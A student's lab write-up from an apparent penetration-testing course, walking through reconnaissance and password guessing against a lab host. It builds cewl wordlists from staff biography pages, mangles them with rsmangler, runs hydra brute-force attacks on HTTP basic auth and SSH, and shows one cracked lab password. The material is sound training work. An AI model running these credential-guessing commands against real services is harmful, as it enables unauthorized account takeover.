# Lab 5.1: Password-Guessing

**Scenario**

10.0.5.21 has a listing of bios that can in turn be used in information gathering.  If successful you can gain access to hidden resources and possibly a login or two.

***

Commands Used

```sh
nslookup 10.0.5.21 10.0.5.22 

nmap --top-ports 100 10.0.5.21

nmap -sV -p 22,80 10.0.5.21

searchsploit 
```
***

### NSLookup

Use a specific DNS server to look up a hostname or reverse lookup and IP address.

`nslookup -vc 10.0.5.21 10.0.5.22`

`10.0.5.21` is the target

`10.0.5.22` is the DNS server

`vc` old name for tcp flag

### Password Guessing

Running some quicker tests to try and uncover a few accounts that may be using easy-to-guess passwords may provide a simple initial foothold.  We will come back to other password-cracking techniques later in the exploit stage - as many of them are more beneficial once you have some access to the systems.

1. Went to http://10.0.5.21/ and collected a list of staff names

* Frodo
* Pippin
* Bilbo

### Hacking the Shire Staff

#### Wordlists and Dictionaries

The Custom Wordlist Generator(cewl) included in Kali, crawls websites and creates a custom wordlist.  Spend some time reading the man page.  You will need to play with the depth flag to single out a member's biography. Password-guessing tools use wordlists/dictionaries to test combinations of usernames and passwords.
 
[cewl](https://www.kali.org/tools/cewl/)
 

1. Use cewl to create a custom wordlist for the shire bio pages of Frodo, Pippin, Bilbo and Samwise from [http://10.0.5.21/biosLinks to an external site.](http://10.0.5.21/bios) .Make sure you crawl the full page as opposed to the shortened version.

In the interest of time, we will be making a small list.  
To do so:

Pay attention to unique/interesting words

* Proper Nouns
* Create a separate wordlist for each staff member
* Create a smaller variant of the original where you've trimmed out words that will not likely be a password. (The, and, is, from….)

-d 1 (it only checks the page I sent it to directly)

-m 3 (minimum of 3 letter words)

-w (write the collected words into a file)

```sh

cewl -w frodowords.txt -m 3 -d 1 http://10.0.5.21/bios/frodo/

cewl -w bilbowords.txt -m 3 -d 1 http://10.0.5.21/bios/bilbo/

cewl -w samwisewords.txt -m 3 -d 1 http://10.0.5.21/bios/samwise/

cewl -w pippinwords.txt -m 3 -d 1 http://10.0.5.21/bios/pippin/
```

Filter for:

- Location Names

- Capital letters

`grep -v -E '^[a-z]+$' frodowords1.txt > frodo_filtered.txt`

#### Frodo

* Buckland
* Brandywine
* Hobbiton
* Brandybuck
* Baggins

#### Bilbo

* Bungo
* Belladonna
* Hobbit
* Shire

#### Pippin

* Gondor
* Paladin 
* Pelennor
* Eglantine

#### Sam

* Rose
* Bagshot
* Hamfast 
* Bell 

### rsmangler

rsmangler is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags.

[manual](https://github.com/digininja/RSMangler)

* 9-12 characters (use min/max)
* a list under 1,500 entries

```sh
rsmangler --max 12 --min 9 --file frodo.txt --output frodo_mangled.txt
rsmangler --max 12 --min 9 --file sam.txt --output sam_mangled.txt
rsmangler --max 12 --min 9 --file pippin.txt --output pippin_mangled.txt 
rsmangler --max 12 --min 9 --file bilbo.txt --output bilbo_mangled.txt
wc -l *_mangled.txt
```
<img width="260" height="130" alt="image" src="https://github.com/user-attachments/assets/b93ee4dd-3248-469c-b66a-f9e49b7299eb" />

### Password Guessing

##### Target Server: 10.0.5.21

Using what you have during the reconnaissance modules, run a scan to determine any listening tcp services to include the service versions. Provide a screenshot of both your command and results.

`nmap --top-ports 100 10.0.5.21`

<img width="632" height="217" alt="image" src="https://github.com/user-attachments/assets/fc809573-f3af-4a6c-8363-b2cb6a5cb53c" />

`nmap -sV -p 22,80 10.0.5.21`

```sh 
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.0 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.37 ((rocky))
```

### dirb command

`dirb http://10.0.5.21 -r `

- r (turns of recusion)

<img width="422" height="258" alt="image" src="https://github.com/user-attachments/assets/f3497416-e536-4783-9f61-0eb16d27aa0e" />

<img width="613" height="415" alt="image" src="https://github.com/user-attachments/assets/583d4028-696d-49dd-8857-1cb701bf8160" />


### Cracking the http password

The usernames for our http password protected case will be just the first names for our characters. Such as samwise, pippen, bilbo and frodo.

Start with one of the group member's output lists from rsmangler to try and guess passwords on the target server.  

hydra will give you a false positive if you fail to terminate the protected directory with a /  Make sure to test positives with a browser navigating to the the actual site.

-l (one user)
-P (list of passwords)

```sh
hydra -l samwise -P sam_mangled.txt "http-get://10.0.5.21/admin/"
hydra -l bilbo -P bilbo_mangled.txt "http-get://10.0.5.21/admin/"
hydra -l pippin -P pippin_mangled.txt "http-get://10.0.5.21/admin/"  
hydra -l frodo -P frodo_mangled.txt "http-get://10.0.5.21/admin/"
```

<img width="944" height="230" alt="image" src="https://github.com/user-attachments/assets/79686623-ed24-449f-be9d-a073325572cf" />

<img width="574" height="335" alt="image" src="https://github.com/user-attachments/assets/687ebccb-57a6-40e3-9dc4-992bdb18f9ce" />

### Backtrack attempts on Bilbo

#### Bilbo

* Bungo
* Belladonna
* Hobbit
* Shire

Rivendell

* Took
* Sting
* Hobbiton
* Hill

Pippin 


#### SSH Password Guessing

1. Start the lists over `nano bilbo.txt`

2.  `sudo hydra -l bilbo.baggins -P bilbo_mangled2.txt 10.0.5.21 -t 64 ssh`

3. login: bilbo.baggins   password: Frodo2013

4. Exit and repeat with 3 others




### Deliverable 1. Provide a screenshot that shows the lookup and reported hostname.

<img width="379" height="77" alt="image" src="https://github.com/user-attachments/assets/016f4cd1-e838-44da-86e2-4cd315485deb" />

### Deliverable 2. Using what you have during the reconnaissance modules, run a scan to determine any listening tcp services to include the service versions. Provide a screenshot of both your command and results.

`nmap --top-ports 100 10.0.5.21`

<img width="632" height="217" alt="image" src="https://github.com/user-attachments/assets/fc809573-f3af-4a6c-8363-b2cb6a5cb53c" />

`nmap -sV -p 22,80 10.0.5.21`

```sh 
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.0 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.37 ((rocky))
```

### Deliverable 3. Let's see if we can get a little more information on your website such as hidden directories. Research the dirb command and run it against the webserver.  Turn off recursion.   Provide a screenshot of anything secret you've found.

<img width="441" height="604" alt="image" src="https://github.com/user-attachments/assets/b883100d-79d5-47b4-84d4-657c5fc2438c" />

### Deliverable 4. Provide a screenshot that displays a prompt when attempting to access a protected directory.

<img width="613" height="415" alt="image" src="https://github.com/user-attachments/assets/4dbd6134-1bf2-4bee-bcdb-0333e55f04f8" />

### Deliverable 5. For at least 3 shire staff, bypass authentication on the protected directory using the tool of your choice. Provide screenshot(s) showing the tool execution and the guessed password. (Make sure you validate all of these work)

<img width="559" height="269" alt="image" src="https://github.com/user-attachments/assets/c8102321-eac0-4d33-86b7-2540783f0853" />

### Frodo

<img width="944" height="242" alt="image" src="https://github.com/user-attachments/assets/0df51fd4-4bac-41d9-af16-cff828b79d4f" />

### Sam

<img width="842" height="205" alt="image" src="https://github.com/user-attachments/assets/e567dc30-f27f-4e13-ba21-c50de650eb77" />

### Bilbo

<img width="856" height="211" alt="image" src="https://github.com/user-attachments/assets/4cc57a24-e428-4b27-83d5-e42e9ce45a39" />


### Deliverable 6. Submit screenshots of your tool of choice reporting successful ssh password guesses of at least 3 member's linux accounts.

### Bilbo

<img width="632" height="268" alt="image" src="https://github.com/user-attachments/assets/0b97bd7e-b57a-4f4a-9a71-b6faf7cbb222" />

<img width="846" height="301" alt="image" src="https://github.com/user-attachments/assets/ed7e0115-23af-4d20-ae98-630e80b28dc4" />

### Frodo

<img width="852" height="302" alt="image" src="https://github.com/user-attachments/assets/0a6b35ba-759f-437f-a2a4-3ae1316ed192" />
<img width="635" height="201" alt="image" src="https://github.com/user-attachments/assets/298b9c3c-b01c-4422-9bfa-18cb4f1a6159" />

### Pippin

<img width="858" height="304" alt="image" src="https://github.com/user-attachments/assets/9324b12b-32b1-4be8-8d90-74dd34a8ba8a" />
<img width="633" height="225" alt="image" src="https://github.com/user-attachments/assets/25fdc486-6c8b-4091-ac46-2fd9d845c6f4" />

### Deliverable 8. Reflection. This is a good time to reflect on your own passwords. Answer the following and provide a link (if your wiki is public, just answer in the submission rather than posting your weaknesses to the internet).  

#### Are your own passwords guessable?

Not the new ones but I have to get better at using different ones and not using pets names.

#### Are they repeated over multiple systems and services?

Old ones yes.

#### Are they included in lists such as rockyou? 

Old ones yes. 

#### How can you improve your password tradecraft?

Use a password manager and use long, random strings.

#### What are you doing right?

I am making them long sentences.
